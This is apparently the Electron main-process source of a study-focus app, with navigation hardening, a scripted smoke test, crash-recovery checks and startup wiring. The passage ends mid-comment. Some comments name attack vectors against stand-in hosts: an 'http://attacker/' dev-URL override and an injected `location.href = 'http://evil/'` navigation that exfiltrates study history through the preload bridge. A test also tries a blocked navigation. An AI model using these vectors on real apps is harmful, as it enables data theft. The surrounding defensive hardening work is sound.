import { join } from 'node:path';

import { SchemaDriftError, type Repositories } from '@nerdyapp/core';
import { app, BrowserWindow, dialog, ipcMain, powerMonitor, powerSaveBlocker, shell } from 'electron';

import { EscapeWatcher } from './escape-log.js';
import { ExitController } from './exit-friction.js';
import { FocusedModeController } from './focused-mode.js';
import { pushSessionEvent, registerIpc } from './ipc.js';
import { SessionController } from './session-controller.js';

/**
 * Where the built `out/` directory is, supplied BY THE ENTRY FILE.
 *
 * Two wrong answers were tried first, both worth recording:
 *  * `import.meta.url` inside this module points at `out/main/chunks/…`,
 *    because rollup hoists shared code into a chunk — so `../renderer` resolved
 *    to `out/main/renderer` and the window silently loaded nothing.
 *  * `app.getAppPath()` returns the directory of the script Electron was given,
 *    which is `out/main` when launched as `electron out/main/index.js` — and
 *    the two builds cannot both be launched via the package.json `main` field.
 *
 * The entry files are rollup *inputs*, so they are never chunked and their own
 * `import.meta.url` is always `out/main/<entry>.js`. That is the one stable
 * anchor, so they pass it in.
 */
let outRoot = '';

/**
 * What the two executables differ by. `nerdyapp.exe` passes the SQLite
 * bindings; `nerdyapp-test.exe` passes in-memory fixtures and opens no
 * database at all (V3 spec §5).
 */
export interface AppBindings {
  /** Shown in the title bar so the two builds are never confused at a glance. */
  readonly label: string;
  /** True only for the product build. The test build must never touch a file. */
  readonly usesDatabase: boolean;
  /** Absolute path of the built `out/` directory. See the note on `outRoot`. */
  readonly outRoot: string;
  /**
   * Built AFTER `app.whenReady()`, because the product binding needs
   * `app.getPath('appData')` and runs crash recovery — both of which must
   * happen before a window can exist, and neither of which is available at
   * module load.
   */
  readonly open: () => OpenedBindings;
}

/** What a binding hands back once it has opened whatever it is backed by. */
export interface OpenedBindings {
  repositories: Repositories;
  close: () => void;
  /** Present only on the product binding — the test build has nothing to back up. */
  backupTo?: (targetPath: string) => void;
}

const isSmoke = process.argv.includes('--smoke');

/**
 * The two halves of the automated crash-recovery check (P31D).
 *
 * `--crash-arm` drives a real session to a paused → resumed → paused state and
 * then STAYS ALIVE, so the parent script can kill the process outright. Nothing
 * closes the database and nothing writes `ended_at`, which is precisely the
 * state a crash leaves behind.
 *
 * `--crash-verify` relaunches against the same directory — recovery runs at
 * open, as it always does — and reads the result back out of the Stats view.
 *
 * These are `--smoke`-family flags on the same footing as `--smoke` itself:
 * they only ever do anything on a build already told to run headlessly, and the
 * product path is untouched. They REDUCE the manual kill test, they do not
 * replace it: a killed process is not a lost power supply, and no scripted
 * flow watches the app the way a person does.
 */
const isCrashArm = isSmoke && process.argv.includes('--crash-arm');
const isCrashVerify = isSmoke && process.argv.includes('--crash-verify');

// CI runners have no usable GPU, and the resulting "GPU state invalid" churn is
// noise at best and a hang at worst. Must be called before `whenReady`.
if (isSmoke) app.disableHardwareAcceleration();

function createWindow(bindings: AppBindings): BrowserWindow {
  const win = new BrowserWindow({
    width: 1280,
    height: 860,
    // A floor, not decoration: the survey dialog scrolls its own body, so a
    // window resized short enough puts Save below the fold — and reaching it
    // then costs a WHEEL, which the interaction counter cannot observe. The
    // budget would still read 2 while the user spent 3 (budget review,
    // finding 5). 600 keeps the dialog whole; the design is a fixed desktop
    // canvas and never claimed to work smaller.
    minHeight: 600,
    minWidth: 900,
    show: !isSmoke,
    title: bindings.label,
    webPreferences: {
      preload: join(outRoot, 'preload', 'index.cjs'),
      // The renderer must never reach SQLite or the filesystem. `core` runs in
      // this process; everything the window can do crosses an explicitly
      // allowlisted preload surface (plan P31B, decision B2).
      contextIsolation: true,
      nodeIntegration: false,
      sandbox: true,
    },
  });

  // Gated on isPackaged: without it, `set ELECTRON_RENDERER_URL=http://attacker/`
  // makes an attacker's page BE the app window, holding the preload bridge and
  // with no CSP. The dev server is a development affordance and has no business
  // in a shipped binary.
  const devUrl = app.isPackaged ? undefined : process.env['ELECTRON_RENDERER_URL'];
  if (devUrl !== undefined) {
    void win.loadURL(devUrl);
  } else {
    void win.loadFile(join(outRoot, 'renderer', 'index.html'));
  }
  return win;
}

/**
 * THE RENDERER MAY NEVER LEAVE ITS OWN DOCUMENT.
 *
 * Without this, one line of injected script — `location.href = 'http://evil/'` —
 * navigates the window to an attacker-controlled origin that still holds the
 * full preload bridge, and the meta CSP does NOT follow: it died with the local
 * document. An independent review demonstrated exactly this inside the real
 * built app, reading the entire study history from a remote page and
 * exfiltrating it.
 *
 * The precondition is script execution in the renderer, which is not exotic for
 * an app whose roadmap adds seven views plus an in-app notepad and editor
 * (masterplan §7, Phase 7), and which bundles third-party dependencies.
 *
 * Note `window.open` was verified NOT to inherit the bridge in this
 * configuration — the child gets `undefined`. `will-navigate` is the real
 * vector, and denying window opens is defence in depth rather than the fix.
 */
function hardenNavigation(): void {
  app.on('web-contents-created', (_event, contents) => {
    contents.on('will-navigate', (event, url) => {
      const current = contents.getURL();
      // Same-document navigation only. Anything else — including the dev server
      // reloading itself — must be an explicit load from this process.
      if (url !== current) {
        event.preventDefault();
        console.warn(`[nerdyapp] blocked navigation to ${url}`);
      }
    });
    contents.setWindowOpenHandler(({ url }) => {
      console.warn(`[nerdyapp] blocked window.open to ${url}`);
      return { action: 'deny' };
    });
    contents.on('will-attach-webview', (event) => {
      event.preventDefault();
    });
  });
}

/**
 * Drives a REAL session through the real UI, headlessly.
 *
 * "The window mounted" was all the previous smoke claimed, and it would have
 * stayed green with every button broken. This clicks: create a subject → start
 * → pause → resume → distraction → end → read history. It goes through the
 * preload allowlist, IPC, the controller and the bound repositories, so it is
 * the first check that exercises the whole stack in the direction a user does.
 *
 * It still cannot see. Whether the window LOOKS right stays on Isaac's manual
 * list, and so does the real crash-recovery kill test — no scripted flow
 * substitutes for pulling the power on a running process.
 */
/**
 * The red channel of one composited pixel — the project's only way to assert
 * something the DOM cannot see.
 *
 * WAITS FOR A REAL PAINT FIRST. `capturePage` returns the last COMPOSITED
 * frame, and a dialog is in the DOM before it is on the screen: the first
 * version of the scrim check read 154 on one run and 243 on the next, at the
 * same coordinate, on the same build. A flaky visual assertion is worse than
 * none — it teaches everyone to re-run until green.
 *
 * Two animation frames (the first fires before the new frame is composited)
 * plus a settle. Deliberately NOT a retry loop that stops when the pixel looks
 * right, which would be unfailable by construction.
 */
async function sampleRed(
  win: BrowserWindow,
  js: (expr: string) => Promise<unknown>,
  x: number,
  y: number,
): Promise<number> {
  await js(`new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(() => r(true))))`);
  await new Promise((r) => setTimeout(r, 400));
  const shot = await win.webContents.capturePage();
  const { width } = shot.getSize();
  // `toBitmap`, not `getBitmap`: the latter hands back a view onto memory the
  // compositor may reuse, and is typed `void` in these Electron typings.
  const bitmap = shot.toBitmap();
  // Electron's bitmap is BGRA.
  return bitmap[(y * width + x) * 4 + 2] ?? 255;
}

async function runSmokeFlow(win: BrowserWindow): Promise<boolean> {
  const failures: string[] = [];

  // A rejected executeJavaScript (a selector that does not exist yet, a thrown
  // handler) must FAIL the smoke, not hang it: the pre-rewrite flow left the
  // rejection unhandled, and the app sat open forever with nothing printed.
  const js = async (expr: string): Promise<unknown> => {
    try {
      return await win.webContents.executeJavaScript(expr);
    } catch (error) {
      failures.push(`script failed: ${String(error)} — in: ${expr.replace(/\s+/g, ' ').slice(0, 100)}`);
      return undefined;
    }
  };
  const wait = async (ms: number): Promise<void> => {
    await new Promise((r) => setTimeout(r, ms));
  };
  const settle = async (): Promise<void> => {
    await wait(250);
  };
  const text = async (): Promise<string> => ((await js('document.body.innerText')) ?? '') as string;
  const click = async (testId: string): Promise<void> => {
    await js(`document.querySelector('[data-testid="${testId}"]').click()`);
    await settle();
  };
  /** Polls for a testid so an async re-render cannot race the next step. */
  const waitFor = async (testId: string, timeoutMs = 5000): Promise<boolean> => {
    const deadline = Date.now() + timeoutMs;
    for (;;) {
      const present = (await js(
        `document.querySelector('[data-testid="${testId}"]') !== null`,
      )) as boolean;
      if (present) return true;
      if (Date.now() > deadline) return false;
      await wait(100);
    }
  };
  /**
   * Dispatches a click WITHOUT awaiting the renderer's answer.
   *
   * For the one click that destroys the window: `executeJavaScript` on a
   * webContents that is torn down mid-call never settles, so awaiting it hangs
   * the smoke forever — which it did, silently, until the run was killed by a
   * timeout. A hang is the worst failure shape a check can have, because it
   * looks like work.
   */
  const clickNoWait = (testId: string): void => {
    void win.webContents
      .executeJavaScript(`document.querySelector('[data-testid="${testId}"]').click()`)
      .catch(() => undefined);
  };

  /** Polls a native predicate to settle — for window flags, which change async. */
  const until = async (pred: () => boolean, timeoutMs = 4000): Promise<boolean> => {
    const deadline = Date.now() + timeoutMs;
    for (;;) {
      if (pred()) return true;
      if (Date.now() > deadline) return false;
      await wait(100);
    }
  };

  const check = (name: string, ok: boolean, saw: string): void => {
    if (!ok) failures.push(`${name} — saw: ${saw.replace(/\s+/g, ' ').slice(0, 160)}`);
    console.log(`  ${ok ? 'PASS' : 'FAIL'}  ${name}`);
  };

  console.log('=== SMOKE FLOW ===');
  const name = `Smoke ${String(Date.now())}`;

  // The Modernist type must actually load in the artefact (spec §8 risk 1) —
  // the source can say Archivo all it likes; only the built app knows whether
  // the CSP admits the font files.
  const fonts = (await js(
    `document.fonts.ready.then(() => document.fonts.check('800 34px Archivo') && document.fonts.check('400 13px Archivo'))`,
  )) as boolean;
  check('the Archivo faces load under the CSP', fonts, String(fonts));

  // 1. Create a subject through the real dialog.
  await click('nav-subjects');
  await waitFor('new-subject');
  await click('new-subject');
  await waitFor('subject-name');
  await js(
    `(() => { const i = document.querySelector('[data-testid="subject-name"]');
      i.value = ${JSON.stringify(name)};
      i.dispatchEvent(new Event('input', { bubbles: true })); })()`,
  );
  await click('subject-submit');
  check('a subject can be created', (await text()).includes(name), await text());

  // 2. Start it from Today. A <select> needs input AND change to reach v-model.
  await click('nav-today');
  await waitFor('today-subject');
  // Select OUR subject by its label, not by position: the test build's fixture
  // binding seeds example subjects, so "the last option" is the oldest seed —
  // the first run of this flow started a seeded subject and then failed to find
  // its own name in history.
  await js(`(() => { const s = document.querySelector('[data-testid="today-subject"]');
    s.value = [...s.options].find((o) => o.text === ${JSON.stringify(name)}).value;
    s.dispatchEvent(new Event('input', { bubbles: true }));
    s.dispatchEvent(new Event('change', { bubbles: true })); })()`);
  await click('today-start');
  // The mode is asked per session, before anything is written.
  await waitFor('mode-prompt');
  await click('mode-focus');
  await waitFor('focus-timer');
  check('a session starts', (await text()).includes('00:00:0'), await text());

  // P32A: choosing Focus is now a window-state change, not a label. Asserted
  // against the WINDOW, not the DOM — the artefact, not the source.
  //
  // Polled, not point-sampled: `setFullScreen` is ASYNC on Windows (the
  // 'enter-full-screen' event fires a frame or two later, and always-on-top
  // reads false during the transition). The window flags are the truth, so we
  // wait for them to settle rather than assert on a frame mid-transition.
  //
  // ⚠️ ENVIRONMENT PRECONDITION, learned the hard way in P32B: close any
  // EXCLUSIVE-FULLSCREEN application before running this. Windows refuses
  // WS_EX_TOPMOST to other windows while one holds the foreground, so
  // `isAlwaysOnTop()` reads false however correct the code is, and this check
  // plus `verify:crash`'s `=== CRASH ARM RESTRICTED ===` both fail together
  // with everything else green. That combination means "check the desktop",
  // not "the restriction broke" — it was reproduced on an unmodified `main`
  // while a fullscreen game was running, having passed minutes earlier.
  const restricted = await until(() => win.isFullScreen() && win.isAlwaysOnTop());
  check(
    'the focused window is fullscreen and topmost',
    restricted,
    `fullscreen=${String(win.isFullScreen())} topmost=${String(win.isAlwaysOnTop())}`,
  );

  const elapsedNow = async (): Promise<string> =>
    ((await js('document.querySelector(\'[data-testid="focus-timer"]\').innerText')) ?? '') as string;

  // 3. The clock must actually ADVANCE. Without this the whole flow passes with
  // elapsed hard-coded to zero — probed, and it did — because a sub-second
  // smoke displays 00:00:00 either way.
  await wait(1300);
  check('the elapsed time advances', /00:00:0[1-9]/.test(await elapsedNow()), await elapsedNow());

  // 4. ...and must FREEZE while paused. This is the assertion a tick counter
  // cannot satisfy, which is the regression architecture.md §3.4 forbids.
  await click('toggle-pause');
  check('the session pauses', (await text()).includes('PAUSED'), await text());
  const frozenAt = await elapsedNow();
  await wait(1300);
  check('the elapsed time freezes while paused', (await elapsedNow()) === frozenAt, await elapsedNow());

  // 5. Resume.
  await click('toggle-pause');
  check('the session resumes', !(await text()).includes('PAUSED'), await text());

  // 6. The distraction button must show the count it got back — stronger than
  // the old "no Error appeared", which left the button free to record nothing.
  await click('self-report');
  const countText = ((await js(
    `document.querySelector('[data-testid="self-report-count"]')?.innerText ?? ''`,
  )) ?? '') as string;
  check('the distraction count reads ×1', countText.includes('×1'), countText);

  /*
   * 6a. THE ESCAPE LOG (P32B).
   *
   * ⚠️ THE EVENTS ARE SYNTHETIC, AND THAT LIMIT IS REAL. The smoke window is
   * created with `show: false`, so it never holds OS focus and a genuine
   * blur/focus pair is not available headlessly. `BrowserWindow` and
   * `powerMonitor` are EventEmitters, so emitting drives the identical
   * listeners, the real watcher, the real insert and the real render — what it
   * does NOT prove is that Windows delivers those events at all. That stays on
   * the manual list, with the visual walkthrough.
   */
  win.emit('blur');
  await wait(1300); // over the floor, so this is an interruption and not flicker
  win.emit('focus');
  const backUp = await waitFor('return-prompt');
  check('coming back from a switch-away raises the return prompt', backUp, String(backUp));
  await click('return-dismiss');
  check(
    'the return prompt is dismissed in one interaction',
    (await js('document.querySelector(\'[data-testid="return-prompt"]\') === null')) as boolean,
    await text(),
  );

  // A flick, deliberately under the floor: this must leave NO row. Without it
  // the debounce could be deleted and every check here would stay green.
  win.emit('blur');
  await wait(120);
  win.emit('focus');
  await settle();

  /*
   * The lock pair, the second kind. No prompt for this one (decision F2).
   *
   * The trailing `focus` is REQUIRED here and models what Windows does. When
   * `unlock-screen` wins the race against `focus`, the watcher re-arms if the
   * window is not yet in the foreground — otherwise a user who unlocks straight
   * into another application is never recorded again. In the product the focus
   * lands microseconds later and the debounce discards that re-armed absence;
   * in the smoke the window is `show: false` and so reports unfocused forever,
   * which left the re-armed absence open until the session end flushed it as a
   * second, spurious `app_switch`. Emitting the focus immediately reproduces
   * the real ordering rather than papering over the assertion.
   */
  powerMonitor.emit('lock-screen');
  await wait(1300);
  powerMonitor.emit('unlock-screen');
  // AFTER the unlock handler has settled, not synchronously with it. The
  // re-arm happens once `screenUnlocked`'s write resolves, so a focus emitted
  // in the same tick lands BEFORE the absence it is supposed to close and
  // no-ops — which is the inverse of the real ordering, where the OS focus
  // arrives on a later turn of the loop.
  await settle();
  win.emit('focus');
  await settle();

  /*
   * 6b. EXIT FRICTION. Ask the OS to close the window mid-session.
   *
   * This is the one check that exercises the whole loop through a real
   * `close` event: interception in main, the doorbell, the renderer's prompt,
   * the answer coming back, and the row landing in the log.
   */
  win.close();
  const promptUp = await waitFor('exit-prompt');
  check('closing during a focused session is intercepted, not obeyed', promptUp, String(promptUp));
  check('the window is still open', !win.isDestroyed(), String(win.isDestroyed()));

  /*
   * And the prompt is VISIBLE OVER the fullscreen topmost window (spec risk 1).
   * DOM cannot see stacking: a dialog painted beneath a topmost window is
   * present, queryable, and invisible — the app would simply look hung. The
   * scrim dims the ground to ~154, so a light pixel here means nothing is
   * covering the window.
   */
  const promptRed = await sampleRed(win, js, 40, 300);
  check(
    'the exit prompt is actually visible over the focused window',
    promptRed < 200,
    `pixel(40,300) red=${String(promptRed)} (an undimmed 243 means the dialog is not on top)`,
  );

  // Keep studying: the session survives, and the refusal is logged.
  await click('exit-stay');
  check(
    'the session survives a refused exit',
    (await js('document.querySelector(\'[data-testid="focus-timer"]\') !== null')) as boolean,
    await text(),
  );

  // 7. End. The survey opens on the End click itself, and is answered in two
  // interactions — the same budget the component tests count mechanically.
  await click('end');
  const surveyUp = await waitFor('survey-dialog');
  check('the survey opens when the session ends', surveyUp, String(surveyUp));
  /*
   * THE FIRST CHECK IN THIS PROJECT THAT LOOKS AT PIXELS.
   *
   * Everything else asserts DOM: jsdom has no layout engine and no compositor,
   * so a modal whose scrim silently stopped painting would leave every test,
   * both smokes and the honesty guards green while the app shipped a dialog
   * floating over a live, clickable-looking UI.
   *
   * Sampled far outside the dialog, in the sidebar. Un-dimmed ground is
   * #F3F2F2 (243); a 42% ink wash puts it at 0.42×32 + 0.58×243 ≈ 154. The
   * threshold sits between the two, so it fails if the scrim's background is
   * dropped and it fails if the scrim stops covering the viewport.
   *
   * The value was MEASURED, not predicted: this check exists because a
   * reported "the background isn't dimmed" turned out to be a misreading of a
   * screenshot, and nothing in the suite could settle it either way.
   */
  check(
    'the modal scrim actually dims the window',
    (await sampleRed(win, js, 40, 300)) < 200,
    `pixel(40,300) red=${String(await sampleRed(win, js, 40, 300))} ` +
      `(undimmed ground is 243, a 42% wash is ~154)`,
  );
  await click('focus-4');
  await click('survey-save');

  await click('nav-stats');
  await waitFor('history-row');
  const after = await text();
  check('the session appears in history', after.includes(name), after);
  check(
    'no timer is on screen afterwards',
    (await js('document.querySelector(\'[data-testid="focus-timer"]\') === null')) as boolean,
    after,
  );
  // P32A, exit criterion 4's normal-end half: ending the session must release
  // every restriction. Fails if the release path is dropped from sync().
  const released = await until(() => !win.isFullScreen() && !win.isAlwaysOnTop());
  check(
    'the restrictions are released after the session ends',
    released,
    `fullscreen=${String(win.isFullScreen())} topmost=${String(win.isAlwaysOnTop())}`,
  );

  // 8. The inline detail: one Paused and one Distraction, from the real log.
  await click('history-row');
  await waitFor('detail');
  const detail = ((await js(
    `document.querySelector('[data-testid="detail"]')?.innerText ?? ''`,
  )) ?? '') as string;
  check(
    'the pause and the distraction were both recorded',
    detail.includes('Paused') && detail.includes('Distraction'),
    detail,
  );
  // The rating, read back out of the database through a fresh query. THIS is
  // what proves the write crossed IPC — that the dialog closed proves only that
  // the dialog closed.
  check('the survey rating was persisted', detail.includes('Focus 4/5'), detail);
  /*
   * And the refused exit is in the log, read back the same way — WITH ITS
   * OUTCOME. Asserting only the label would pass identically for a refusal and
   * a departure: `blocked` was write-only until P32A's review, so hard-coding
   * or inverting it left every check in the repo green. The log is append-only,
   * so a wrong value here can never be corrected afterwards.
   */
  check('the refused exit was logged', detail.includes('Exit attempt'), detail);
  check('...and recorded as REFUSED, not as a departure', detail.includes('stayed'), detail);

  /*
   * And the escapes (P32B), read back the same way — out of the database,
   * through the real projection, rendered by the real view. Nothing else in the
   * repo drives a blur through to a row: the watcher's unit tests use a fake
   * `logEscape`, so the repository call, the `blocked: false`, the kind
   * reaching `assertKind`, and the label in `interruptionLabel` are all only
   * exercised here.
   */
  check('the switch-away was logged', detail.includes('Switched away'), detail);
  check('the screen lock was logged', detail.includes('Screen locked'), detail);
  // The debounce, in the artefact. Two blur/focus pairs happened and one was
  // under the floor: a second row here means the floor is not applied where it
  // matters, and the escape data decision E1 must be made from would be mostly
  // flicker.
  check(
    'the sub-second flick was NOT logged',
    (detail.match(/Switched away/g) ?? []).length === 1,
    detail,
  );

  /*
   * 9. THE SECURITY CHECK, run BEFORE the leave path — which destroys the
   * window, and a destroyed window cannot be asked where it navigated.
   *
   * Without a will-navigate handler, one line of injected script carries the
   * preload bridge to an attacker-controlled origin, where the meta CSP no
   * longer applies — an independent review demonstrated exactly that inside
   * this app, reading the whole study history from a remote page.
   */
  const before = (await js('location.href')) as string;
  await js(`try { location.href = 'http://127.0.0.1:9/'; } catch (e) {}`);
  await wait(400);
  check(
    'the renderer cannot navigate away from its own document',
    ((await js('location.href')) as string) === before,
    (await js('location.href')) as string,
  );

  console.log('=== RENDERER DOM ===');
  console.log((await text()).trim());

  /*
   * 10. THE LEAVE PATH, end to end — the branch nothing else executes.
   *
   * `exit-leave` appears nowhere else in this package: the flow tests run
   * against a fake gateway whose `completeExit` is a recorder, so four real
   * production lines (the IPC forwarder, the preload method, the controller's
   * approval gate, and `closeWindow`) could each be no-oped with the whole
   * suite green. This drives them.
   *
   * A second focused session, closed for real: prompt → leave → survey → skip
   * → the window actually closes. `destroy()` is what completeExit calls, so
   * `isDestroyed()` is the honest observation. It goes LAST because nothing
   * can run after it.
   */
  await click('nav-subjects');
  await waitFor('start-session');
  await click('start-session');
  await waitFor('mode-prompt');
  await click('mode-focus');
  await waitFor('focus-timer');

  win.close();
  const secondPrompt = await waitFor('exit-prompt');
  check('a second close raises the prompt again', secondPrompt, String(secondPrompt));

  await click('exit-leave');
  const surveyAfterLeave = await waitFor('survey-dialog');
  check('leaving still asks for the survey first', surveyAfterLeave, String(surveyAfterLeave));
  check('the window has NOT closed yet', !win.isDestroyed(), String(win.isDestroyed()));

  // Not awaited: this click ends with the window destroyed (see clickNoWait).
  clickNoWait('survey-skip');
  const closed = await until(() => win.isDestroyed(), 8000);
  check('skipping the survey completes the exit and the window closes', closed, 'still open');

  for (const f of failures) console.log(`  ! ${f}`);
  return failures.length === 0;
}

/**
 * Drives a real session to the state a crash is interesting from, then reports
 * ready and does nothing else. The parent kills the process from here.
 *
 * Paused → resumed → paused, because the recovery watermark is the last
 * PERSISTED write: `updated_at` advances on every pause, so a session killed
 * while paused recovers to a duration the test can predict. A session killed
 * while RUNNING recovers to ~0 by design — the honest lower bound — which is
 * why the manual checklist says so and why this arms a paused one.
 */
async function runCrashArm(win: BrowserWindow): Promise<void> {
  const js = (expr: string): Promise<unknown> => win.webContents.executeJavaScript(expr);
  const wait = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));
  const click = async (testId: string): Promise<void> => {
    await js(`document.querySelector('[data-testid="${testId}"]').click()`);
    await wait(250);
  };
  const waitFor = async (testId: string, timeoutMs = 5000): Promise<void> => {
    const deadline = Date.now() + timeoutMs;
    for (;;) {
      if ((await js(`document.querySelector('[data-testid="${testId}"]') !== null`)) === true) return;
      if (Date.now() > deadline) throw new Error(`[crash-arm] never saw ${testId}`);
      await wait(100);
    }
  };

  const name = `Crash ${String(Date.now())}`;
  await click('nav-subjects');
  await waitFor('new-subject');
  await click('new-subject');
  await waitFor('subject-name');
  await js(
    `(() => { const i = document.querySelector('[data-testid="subject-name"]');
      i.value = ${JSON.stringify(name)};
      i.dispatchEvent(new Event('input', { bubbles: true })); })()`,
  );
  await click('subject-submit');

  await click('nav-today');
  await waitFor('today-subject');
  await js(`(() => { const s = document.querySelector('[data-testid="today-subject"]');
    s.value = [...s.options].find((o) => o.text === ${JSON.stringify(name)}).value;
    s.dispatchEvent(new Event('input', { bubbles: true }));
    s.dispatchEvent(new Event('change', { bubbles: true })); })()`);
  await click('today-start');
  await waitFor('mode-prompt');
  await click('mode-focus');
  await waitFor('focus-timer');

  /*
   * The pause is DELIBERATELY LONGER THAN THE ACTIVE TIME.
   *
   * Active ≈ 3s against ≈ 9s of wall clock. With a short pause the two numbers
   * are within a second of each other and the assertion cannot tell correct
   * recovery from a recovery that folded the pause into the duration — which
   * is the exact regression architecture.md §3.4 forbids, and the one this
   * check exists to catch. Ask what would make it fail: with a 1s pause,
   * nothing would.
   */
  await wait(2000);
  await click('toggle-pause');
  await wait(5000);
  await click('toggle-pause');
  await wait(1000);
  await click('toggle-pause');
  await wait(500);

  const elapsed = (await js(
    'document.querySelector(\'[data-testid="focus-timer"]\').innerText',
  )) as string;
  // P32A: the arm session is FOCUSED, so the window must be restricted at the
  // moment of death — otherwise the verify phase's fail-open assertion would
  // pass vacuously, proving only that a restriction that never engaged is
  // still not engaged. The parent script checks this line. Polled, because
  // setFullScreen settles async on Windows (same reason as the smoke).
  const armDeadline = Date.now() + 4000;
  while (!(win.isFullScreen() && win.isAlwaysOnTop()) && Date.now() < armDeadline) {
    await wait(100);
  }
  console.log(
    `=== CRASH ARM RESTRICTED === ${String(win.isFullScreen() && win.isAlwaysOnTop())}`,
  );
  // The parent waits for this line and then kills the process. Printed AFTER
  // the last pause has been persisted, so the watermark it will be judged
  // against is already on disk.
  console.log(`=== CRASH ARMED === subject=${name} elapsed=${elapsed}`);
}

/** Reads what recovery did, out of the Stats view rather than out of SQL. */
async function runCrashVerify(win: BrowserWindow): Promise<boolean> {
  const js = (expr: string): Promise<unknown> => win.webContents.executeJavaScript(expr);
  const wait = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));

  await js(`document.querySelector('[data-testid="nav-stats"]').click()`);
  await wait(600);
  const rows = (await js(
    `[...document.querySelectorAll('[data-testid="history-row"]')].map((r) => r.innerText)`,
  )) as string[];

  console.log('=== CRASH VERIFY ===');
  for (const row of rows) console.log(`  row: ${row.replace(/\s+/g, ' ')}`);

  const failures: string[] = [];
  /*
   * P32A, exit criterion 4's kill half: the armed session was FOCUSED and died
   * restricted (the arm phase printed proof). A relaunch must come up with no
   * restriction standing — recovery closes the session before the window
   * exists, and restriction state lives in one in-memory boolean, so this can
   * only fail if someone starts persisting it. Which is exactly what this
   * assertion is here to catch, forever.
   */
  if (win.isFullScreen() || win.isAlwaysOnTop()) {
    failures.push(
      `fail-open violated: the relaunched window is restricted ` +
        `(fullscreen=${String(win.isFullScreen())} topmost=${String(win.isAlwaysOnTop())})`,
    );
  }
  if (rows.length !== 1) failures.push(`expected exactly one session, saw ${String(rows.length)}`);
  const row = rows[0] ?? '';
  // The label is the whole point: without it a lower-bound duration is
  // indistinguishable from a real one, and a crashed session must never
  // qualify a streak day.
  if (!row.includes('crashed')) failures.push('the recovered session is not labelled crashed');
  /*
   * The arm phase ran ≈3s of ACTIVE time inside ≈9s of wall clock, with a 5s
   * pause in the middle. So:
   *   * below 2s means the pause bookkeeping lost real work, or the watermark
   *     never advanced (a never-paused kill recovers to ~0 — by design, but
   *     this session was paused twice);
   *   * above 5s means the pause was folded INTO the duration, which is the
   *     regression architecture.md §3.4 forbids. A wall-clock recovery lands
   *     at ~9 and fails here.
   * A 1-second tolerance covers epoch-second truncation at both ends.
   */
  const seconds = /(\d\d):(\d\d):(\d\d)/.exec(row);
  const total =
    seconds === null
      ? -1
      : Number(seconds[1]) * 3600 + Number(seconds[2]) * 60 + Number(seconds[3]);
  if (total < 2 || total > 5) {
    failures.push(
      `recovered duration ${String(total)}s is not the pre-pause active time ` +
        `(expected ~3s of active work inside ~9s of wall clock)`,
    );
  }

  for (const f of failures) console.log(`  ! ${f}`);
  return failures.length === 0;
}

export function start(bindings: AppBindings): void {
  outRoot = bindings.outRoot;

  // A SECOND instance must never open the same database.
  //
  // createSqliteBinding runs recoverCrashedSessions() at open, and recovery
  // cannot distinguish a live session from a crashed one — "unterminated" is
  // the only signal schema v1 carries. So launching the app again mid-session
  // closes the session the user is sitting in front of, as `crashed`, at its
  // last pause watermark. A crashed session can never be surveyed, so a real
  // 90-minute study block becomes unratable and cannot weight the day — and
  // the first window keeps ticking, giving no sign anything went wrong.
  //
  // Only the database-backed build needs this. The test build opens no file,
  // and the smoke runs against a throwaway directory.
  if (bindings.usesDatabase && !isSmoke && !app.requestSingleInstanceLock()) {
    app.quit();
    return;
  }
  hardenNavigation();

  app.on('second-instance', () => {
    const [win] = BrowserWindow.getAllWindows();
    if (win === undefined) return;
    if (win.isMinimized()) win.restore();
    win.focus();
  });
  void app.whenReady().then(async () => {
    // Opened BEFORE the window. For the product this is where the database is
    // created and crash recovery runs; a window that could start a session
    // before recovery finished would have its own session closed as crashed.
    let opened: OpenedBindings;
    try {
      opened = bindings.open();
    } catch (error) {
      /*
       * A REFUSAL MUST BE LEGIBLE, or the guard is just a crash.
       *
       * `openDatabase` refuses a database whose shape is not frozen schema v1
       * (P31D). Thrown from inside this `.then`, that would otherwise become an
       * unhandled rejection: the process dies with a stack trace on a console
       * nobody is looking at, and the user sees the app fail to start with no
       * idea that their data is intact and their file is merely unexpected.
       *
       * The message names every difference and the path, and says the file was
       * not touched — which is the fact that decides what they do next.
       */
      if (error instanceof SchemaDriftError) {
        // Logged as well as shown. `showErrorBox` is MODAL and blocks until
        // someone clicks OK — which is right for a user and a hang for anything
        // automated, so the log line is the only evidence a headless run gets.
        console.error(`[nerdyapp] refusing to open the database:\n${error.message}`);
        if (!isSmoke) {
          dialog.showErrorBox(
            'NerdyApp cannot open this database',
            `${error.message}\n\nNothing has been written to the file.`,
          );
        }
        app.exit(1);
        return;
      }
      throw error;
    }
    app.on('will-quit', () => {
      opened.close();
    });

    const controller = new SessionController(opened.repositories);
    // Late-bound in holders: the window does not exist yet when the handlers
    // are registered, but the closures must already close over wherever the
    // controllers will live. Until the window is built, both are no-ops
    // against nothing — and no session can exist before the window either.
    const focused: { mode?: FocusedModeController } = {};
    const exiting: { ctrl?: ExitController } = {};
    const escaping: { watcher?: EscapeWatcher } = {};

    /**
     * One place to swallow a rejected escape write, loudly.
     *
     * Every escape write is fire-and-forget from an OS event handler, so an
     * uncaught rejection there is an unhandled rejection — which Node takes the
     * process down for. Losing a row is a record we regret; losing the process
     * mid-session is the user's study time.
     */
    const escapeFailed =
      (why: string) =>
      (error: unknown): void => {
        console.error(`[nerdyapp] escape log (${why}) failed: ${String(error)}`);
      };

    // Registered BEFORE the window exists, so the renderer cannot invoke a
    // channel that has no handler yet.
    registerIpc({
      on: (channel, handler) => {
        ipcMain.handle(channel, (_event, ...args: unknown[]) => handler(...args));
      },
      repositories: opened.repositories,
      controller,
      afterSessionMutation: () => {
        const snap = controller.snapshot();
        focused.mode?.sync(snap);
        // Fire-and-forget: reconciliation must not make a session mutation wait
        // on a disk write, and E4's end-of-session flush is the only thing it
        // can produce.
        void escaping.watcher?.sync(snap).catch(escapeFailed('session change'));
      },
      exit: {
        resolveExitAttempt: async (stay) => exiting.ctrl?.resolveExitAttempt(stay),
        completeExit: () => exiting.ctrl?.completeExit(),
        // Hard-coded, verified on this build in the R1 spike. Not a parameter.
        openDndSettings: () => {
          /*
           * THE APP IS SENDING THEM THERE, so the blur that follows is not an
           * escape. Without this, the one button the focused UI puts in front
           * of the user — "Open Windows settings", the DND advice R1 left us
           * with — foregrounds Settings, writes an `app_switch` row, and raises
           * "You stepped away" over the fullscreen window. Every focused
           * session in which someone follows the app's own advice would carry a
